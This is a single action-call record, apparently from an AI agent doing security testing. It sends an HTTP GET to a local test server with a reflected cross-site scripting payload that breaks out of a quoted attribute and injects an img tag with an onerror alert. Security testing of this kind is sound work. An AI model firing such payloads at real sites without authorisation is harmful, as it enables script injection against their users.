# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察双引号闭合属性后注入img标签是否成功执行","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32847/page"},"identifier":"test_attr_breakout_onerror"}
```

